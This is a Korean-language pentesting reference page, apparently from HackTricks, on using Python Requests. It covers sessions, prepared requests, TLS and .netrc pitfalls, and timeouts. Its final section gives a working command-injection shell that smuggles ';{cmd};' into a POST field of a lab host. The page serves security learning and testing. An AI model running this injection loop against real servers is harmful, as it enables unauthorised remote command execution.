# <span class="translation-source-anchor" id="web-requests"></span>웹 요청

{{#include ../../banners/hacktricks-training.md}}

## Python Requests

이 예제에서는 Requests의 문서화된 요청 인수, 응답 속성, 멀티파트 파일 튜플 및 세션을 사용합니다.<sup>[[1]](#references)</sup> `verify=False` 예제는 TLS 인증서 확인을 비활성화하므로 통제된 테스트에서만 사용해야 합니다.<sup>[[1]](#references)</sup>

```python
import random
import re
import string

import requests

url = "http://example.com:80/some/path.php"
params = {"p1":"value1", "p2":"value2"}
headers = {"User-Agent": "fake User Agent", "Fake header": "True value"}
cookies = {"PHPSESSID": "1234567890abcdef", "FakeCookie123": "456"}
proxies = {'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

#Regular Get requests sending parameters (params)
gr = requests.get(url, params=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True)

code = gr.status_code
ret_headers = gr.headers
body_byte = gr.content
body_text = gr.text
ret_cookies = gr.cookies
is_redirect = gr.is_redirect
is_permanent_redirect = gr.is_permanent_redirect
float_seconds = gr.elapsed.total_seconds()

#Regular Post requests sending parameters (data)
pr = requests.post(url, data=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Json Post requests sending parameters(json)
pr = requests.post(url, json=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Post request sending a file(files) and extra values
filedict = {"<FILE_PARAMETER_NAME>" : ("filename.png", open("filename.png", 'rb').read(), "image/png")}
pr = requests.post(url, data={"submit": "submit"}, files=filedict)

#Useful for presenting results in boolean/time based injections
print(f"\rflag: {flag}{char}", end="")




##### Example Functions
target = "http://10.10.10.10:8000"
proxies = {}
s = requests.Session()

def register(username, password):
    resp = s.post(target + "/register", data={"username":username, "password":password, "submit": "Register"}, proxies=proxies, verify=0)
    return resp

def login(username, password):
    resp = s.post(target + "/login", data={"username":username, "password":password, "submit": "Login"}, proxies=proxies, verify=0)
    return resp

def get_info(name):
    resp = s.post(target + "/projects", data={"name":name, }, proxies=proxies, verify=0)
    guid = re.match('<a href="\/info\/([^"]*)">' + name + '</a>', resp.text)[1]
    return guid

def upload(guid, filename, data):
    resp = s.post(target + "/upload/" + guid, data={"submit": "upload"}, files={"file":(filename, data)}, proxies=proxies, verify=0)
    guid = re.match('"' + filename + '": "([^"]*)"', resp.text)[1]
    return guid

def json_search(guid, search_string):
    resp = s.post(target + "/api/search/" + guid + "/", json={"search":search_string}, headers={"Content-Type": "application/json"}, proxies=proxies, verify=0)
    return resp.json()

def get_random_string(guid, path):
    return ''.join(random.choice(string.ascii_letters) for i in range(10))
```

## <span class="translation-source-anchor" id="prepared-requests-for-payload-control"></span>페이로드 제어를 위한 준비된 요청

`PreparedRequest`를 사용하면 요청을 보내기 전에 최종 URL, 헤더 및 인코딩된 본문을 확인할 수 있습니다. 세션 쿠키나 인증을 적용해야 하는 경우 `Session.prepare_request()`를 사용해 요청을 준비합니다(`Request.prepare()`와 달리). 준비된 요청 흐름에서도 환경의 프록시/CA 설정을 적용해야 한다면 명시적으로 `merge_environment_settings()`와 병합합니다.<sup>[[1]](#references)</sup>

```python
s = requests.Session()
req = requests.Request("POST", url, data=b"role=user")
prepped = s.prepare_request(req)
prepped.body = b"role=admin%26debug%3D1"
prepped.headers["Content-Length"] = str(len(prepped.body))

env = s.merge_environment_settings(prepped.url, {}, None, None, None)
r = s.send(prepped, timeout=(3.05, 15), allow_redirects=False, **env)
print(r.request.headers)
print(r.request.body)
```

이는 익스플로잇에 표준과 다른 인코딩이 필요하거나, 구성된 페이로드와 `response.request`에 저장된 요청을 비교할 때 유용합니다. 이는 원시 HTTP를 다루는 기능은 아닙니다. Requests는 대소문자를 구분하지 않는 매핑에 헤더를 저장하므로, 중복 이름을 할당하면 이전 값이 대체됩니다. 잘못된 요청 행이나 [HTTP 요청 밀반입 테스트](../../pentesting-web/http-request-smuggling/README.md)에 필요한 서로 다른 중복 `Content-Length`/`Transfer-Encoding` 필드에는 더 낮은 수준의 전송기를 사용하세요.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="session-isolation-implicit-credentials-and-tls-state"></span>세션 격리, 암묵적 자격 증명 및 TLS 상태

세션은 기본적으로 환경 설정을 신뢰합니다. 명시적 인증이 제공되지 않으면 Requests는 `.netrc`에서 Basic 인증 정보를 가져올 수 있으며, 환경 변수에서 프록시 설정과 CA 번들 경로를 가져올 수도 있습니다. 공격자가 제어하는 URL을 가져오는 스크립트에서는 이러한 암묵적 입력을 비활성화하고, 의도한 실습용 프록시/CA만 명시적으로 설정하세요. 2.32.4 이전 릴리스에서는 악의적으로 조작된 URL이 주어졌을 때 잘못된 호스트의 `.netrc` 자격 증명을 선택할 수 있었습니다. 업그레이드가 불가능한 경우 문서화된 해결 방법은 `Session.trust_env = False`입니다.<sup>[[1]](#references)[[4]](#references)</sup>

```python
s = requests.Session()
s.trust_env = False
s.verify = "/path/to/lab-ca.pem"  # Prefer a lab CA over verify=False
s.proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}
```

`verify=False`를 사용하는 세션은 검증된 TLS가 필요한 세션과 분리하세요. Requests 2.32.0 이전 버전에서는 `verify=False`로 처음 열린 연결이 이후 같은 출처의 요청에서 `verify=True`를 지정하더라도 재사용될 수 있었습니다. 업그레이드하면 이러한 풀 상태 문제가 해결되지만, 격리하면 익스플로잇 스크립트를 더 쉽게 감사할 수도 있습니다.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="reliable-exploit-loops"></span>안정적인 익스플로잇 루프

Requests에는 기본 시간 제한이 없습니다. `(connect, read)` 시간 제한은 총 경과 시간 기준의 마감 시간이 아닙니다. 읽기 구성 요소는 클라이언트가 수신 바이트 사이에 기다리는 시간을 제한합니다. 대상이 `Location`을 제어하는 경우 자동 리디렉션을 비활성화한 다음, 새 요청을 보내기 전에 각 홉을 검증하세요. 리디렉션이 활성화되어 있다면 `response.history`를 확인하세요. 크거나 악의적인 응답에는 `stream=True`를 사용하고, 크기를 제한한 청크 단위로 반복 처리한 다음, 컨텍스트 관리자로 응답을 닫아 풀링된 연결을 해제하세요.<sup>[[1]](#references)</sup>

```python
limit = 2 * 1024 * 1024
body = bytearray()

with s.get(url, timeout=(3.05, 10), allow_redirects=False, stream=True) as r:
    print(r.status_code, r.headers.get("Location"))
    for chunk in r.iter_content(64 * 1024):
        if len(body) + len(chunk) > limit:
            raise ValueError("response exceeds limit")
        body.extend(chunk)
```

## <span class="translation-source-anchor" id="python-cmd-to-exploit-an-rce"></span>RCE를 익스플로잇하는 Python 명령어

명령 루프는 Python의 `Cmd`를 서브클래싱합니다. `default` 메서드는 인식되지 않는 명령 접두사를 처리하고, `cmdloop`는 입력 행을 디스패치하며, `re.DOTALL`은 추출 패턴이 줄바꿈을 가로지르도록 합니다.<sup>[[2]](#references)[[3]](#references)</sup>

```python
import requests
import re
from cmd import Cmd

class Terminal(Cmd):
    prompt = "Inject => "

    def default(self, args):
        output = RunCmd(args)
        print(output)

def RunCmd(cmd):
    data = { 'db': f'lol; echo -n "MYREGEXP"; {cmd}; echo -n "MYREGEXP2"' }
    r = requests.post('http://10.10.10.127/select', data=data)
    page = r.text
    m = re.search('MYREGEXP(.*?)MYREGEXP2', page, re.DOTALL)
    if m:
        return m.group(1)
    else:
        return 1


term = Terminal()
term.cmdloop()
```



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Requests 개발자 인터페이스](https://requests.readthedocs.io/en/stable/api/)
- [2] [Python `cmd` — 줄 단위 명령 인터프리터 지원](https://docs.python.org/3/library/cmd.html)
- [3] [Python `re` — 정규식 연산](https://docs.python.org/3/library/re.html)
- [4] [악의적인 URL을 통한 `.netrc` 자격 증명 유출에 취약한 Requests](https://github.com/psf/requests/security/advisories/GHSA-9hjg-9r4m-mvj7)
- [5] [Requests `Session` 객체는 `verify=False`로 첫 요청을 보낸 후 요청을 검증하지 않음](https://github.com/psf/requests/security/advisories/GHSA-9wx4-h78v-vm56)
{{#include ../../banners/hacktricks-training.md}}
